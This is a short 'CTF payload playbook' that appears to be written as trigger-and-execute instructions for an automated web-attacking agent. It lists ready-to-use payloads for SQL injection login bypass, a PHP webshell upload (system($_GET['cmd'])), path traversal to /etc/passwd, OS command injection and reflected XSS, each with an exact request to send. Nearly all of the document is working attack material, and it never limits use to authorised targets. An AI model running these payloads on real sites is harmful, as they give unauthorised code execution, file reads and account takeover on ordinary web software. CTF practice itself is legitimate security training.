# ELITE CTF PAYLOAD PLAYBOOK & STRATEGY GUIDE
This document contains high-success payloads for bypassing CTF challenges. Use these payloads exactly as written when the target surface matches the trigger conditions.

## 1. SQL Injection (Authentication Bypass)
[TRIGGER]: You see a login form with `type="text"` or `type="password"`. 
[STRATEGY]: Do not brute force passwords. Inject SQL logic into the username field to force the backend database to return TRUE.
[PAYLOAD 1 - Classic Boolean]: ' OR '1'='1
[PAYLOAD 2 - Commenting out]: admin' -- -
[PAYLOAD 3 - MySQL Specific]: admin' #
[EXECUTION]: Set `params: {"username": "' OR '1'='1", "password": "x"}`

## 2. Unrestricted File Upload (PHP Webshell)
[TRIGGER]: You see an input field with `type="file"`.
[STRATEGY]: The goal is to upload a file containing executable code. Once uploaded, you MUST navigate to the uploaded file's URL to execute the code and read the flag.
[PAYLOAD 1 - Basic System Shell]: FILE:shell.php:<?php system($_GET['cmd']); ?>
[PAYLOAD 2 - Auto-Cat Flag]: FILE:flag_reader.php:<?php system('cat /flag.txt'); ?>
[EXECUTION]: Set `params: {"userfile": "FILE:shell.php:<?php system('cat /flag.txt'); ?>"}`. 
[NEXT TASK]: Immediately send a web_request to `/uploads/shell.php` or `/shell.php` to trigger it!

## 3. Local File Inclusion (LFI)
[TRIGGER]: You see a URL parameter that loads a file or page, such as `?page=about.php`, `?file=document.pdf`, or `?lang=en`.
[STRATEGY]: Use directory traversal characters (`../`) to escape the web directory and read sensitive system files like `/etc/passwd` or `/flag.txt`.
[PAYLOAD 1 - Standard Traversal]: ../../../../etc/passwd
[PAYLOAD 2 - Deep Traversal]: ../../../../../../../../flag.txt
[PAYLOAD 3 - Null Byte Bypass]: ../../../etc/passwd%00
[EXECUTION]: Change target path to: `/index.php?page=../../../../flag.txt`

## 4. OS Command Injection (RCE)
[TRIGGER]: You see a form or parameter that seems to interact with the operating system, like a "Ping tool", "Network Lookup", or "IP Tracer".
[STRATEGY]: Use command separators (`;`, `|`, `&&`) to chain your own commands after the legitimate one.
[PAYLOAD 1 - Semicolon Separator]: ; ls -la
[PAYLOAD 2 - Pipe Separator]: | cat /flag.txt
[PAYLOAD 3 - AND Separator]: && cat flag.txt
[EXECUTION]: Set `params: {"ip": "127.0.0.1; cat /flag.txt"}`

## 5. Cross-Site Scripting (Reflected XSS)
[TRIGGER]: You see a "Search" bar or a URL parameter like `?q=` where your input is reflected directly onto the page text.
[STRATEGY]: Inject HTML/JavaScript tags to see if the server sanitizes them.
[PAYLOAD 1 - Basic Alert]: <script>alert(1)</script>
[PAYLOAD 2 - Image Error]: <img src=x onerror=alert(1)>
[EXECUTION]: Change target path to: `/search?q=<script>alert(1)</script>`